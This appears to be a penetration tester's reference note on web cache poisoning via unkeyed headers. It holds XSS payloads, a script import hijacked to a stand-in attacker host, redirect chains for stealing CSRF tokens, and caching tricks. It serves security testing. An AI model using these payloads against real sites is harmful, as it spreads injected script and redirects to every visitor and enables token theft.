# Poisoning via unkeyed inputs (design flaws)

The classic class: a header/cookie the cache ignores changes the response. Enumerate with Param Miner;
always cache-bust.

## Headers worth trying (unkeyed, change the response)
- `X-Forwarded-Host`, `X-Host`, `X-Forwarded-Server` - override the host used to build URLs / routing.
- `X-Forwarded-Scheme`, `X-Forwarded-Proto` - trigger http/https redirects.
- `X-Forwarded-Port` - reflected into redirect port (CPDoS).
- `X-Original-URL`, `X-Rewrite-URL` - override the request PATH (Symfony/Zend/Drupal; also WAF/auth bypass).
- Odd ones: `X-Forwarded-Scheme`, `translate`, `bucket`, `path_info`, `X-Forwarded-SSL`. Expand the
  wordlist (Kettle scoured the top 20k PHP projects for header names).
- Also test the **underscore variant** of any header the cache keys: `X_Forwarded_Host` collapses to
  the same backend variable (`HTTP_X_FORWARDED_HOST`) but looks unkeyed to the cache (Intigriti).

## Reflected into a URL -> cached XSS
```
GET /en?cb=1
X-Forwarded-Host: a."><script>alert(document.domain)</script>
->
<meta property="og:image" content="https://a."><script>alert(document.domain)</script>"/>
```
If reflected unencoded into an attribute/tag, you get XSS; confirm it caches (re-request without the
header). Open Graph `og:url` override -> hijack what gets shared on social media.

## Reflected into a script/resource import -> JS hijack
```
X-Host: attacker.net   ->   <script src="https://attacker.net/foo.js"></script>
```
Full control of the page (host the JS). Watch for mixed-content (http redirect on an https page may be
blocked except on Safari/Edge quirks).

## Chaining unkeyed inputs
One input alone may be inert; combine:
```
X-Forwarded-Host: attacker.com      (overrides host in the Location)
X-Forwarded-Scheme: nothttps        (triggers a 301 redirect)
-> Location: https://attacker.com/en   (arbitrary open redirect -> steal CSRF tokens / phishing)
```

## DOM-based cache poisoning
The header controls an HTML attribute that JS reads to fetch a resource:
```
X-Forwarded-Host: attacker.net  ->  <body data-site-root="https://attacker.net/">
```
Browse the site with a `X-Forwarded-Host: id.collaborator` match/replace rule to see which pages make
a JS-driven request to your host; serve a malicious version of that resource (e.g. an i18n JSON with
`{"Show more":"<svg onload=alert(1)>"}`) -> stored DOM XSS for everyone who sees that text. The JSON
is fetched cross-origin, so the exploit server must return `Access-Control-Allow-Origin: *`. If the
JSON sink reflects into `innerHTML`, `<img src=x onerror=...>` fires (a bare `<script>` would not).

### Flipping a GATED client-side sink via a cached redirect (chain two cache entries)
The DOM sink may only run under a condition the attacker doesn't control, e.g.
`lang in j && lang.toLowerCase() != 'en' && translate(j[lang]...)` - it skips English users, and the
`lang` comes from the victim's own cookie. You cannot set the victim's cookie, so flip it with a
SECOND cached entry: find a request that server-side sets the cookie (`POST /setlang/es` -> `Set-Cookie:
lang=es` + redirect), but that response is usually uncacheable because of `Set-Cookie`. Look for a path
NORMALIZATION redirect you CAN cache: if the app accepts backslashes and 302-normalizes them,
`GET /` with `X-Original-URL: /setlang\es` returns a cacheable 302 -> `/setlang/es`. Poison `/` with
that (forces every visitor, including English users, through `/setlang/es` -> onto the poisoned
localized page) AND poison the localized page's JSON import in parallel; keep both entries poisoned
until the victim lands. (PortSwigger "Combining web cache poisoning vulnerabilities", EXPERT.)

## Route poisoning (SaaS / multi-tenant)
`X-Forwarded-Host`/`X-Forwarded-Server` used for INTERNAL routing: register on the SaaS (HubSpot,
Ghost), host your payload on your tenant, then force the victim domain to serve your tenant's response
(cached by the CDN). Ghost: `X-Forwarded-Host: yourtenant.ghost.io` -> redirect to your custom domain.

## X-Original-URL path override -> wrong-page / internal-cache poisoning
`GET /education?x=y` with `X-Original-URL: /gambling` -> cache key `/education?x=y`, content from
`/gambling`. Drupal's internal cache also keys the query string from X-Original-URL -> override the
query. Combined with a Drupal open redirect (`?destination=https://evil.net\@site/`) -> persistent
redirect hijack of JS imports and nested internal->external cache poisoning (CVE-2018-14773).

## Getting it cached
Whether a response caches depends on extension/content-type/route/status/headers. Tricks: target a
page that already sets `Cache-Control: public, max-age=...`; include the cookie the CDN wants before it
caches; time the poison to `Age`+`max-age` expiry; for regional CDNs (CloudFront/Cloudflare) target the
specific colo the victim/Facebook hits (use `/cdn-cgi/trace`, route via that cache's IP).
